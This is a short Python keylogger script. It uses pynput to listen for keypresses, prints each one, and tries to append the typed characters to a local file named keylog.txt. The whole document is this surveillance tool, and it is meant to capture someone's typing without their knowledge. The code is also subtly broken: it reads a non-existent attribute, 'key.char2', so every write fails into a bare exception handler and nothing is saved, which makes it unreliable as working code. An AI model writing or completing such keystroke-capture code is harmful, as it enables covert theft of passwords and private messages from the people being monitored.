from pynput import keyboard
def keypressed(key):
    print(str(key))
    with open("keylog.txt",'a') as logkey:
        try:
            char=key.char2
            logkey.write(char)
        except:
            print("error getting char")
if __name__ =="__main__":
    listener = keyboard.Listener(on_press=keypressed)
    listener.start()
    input()


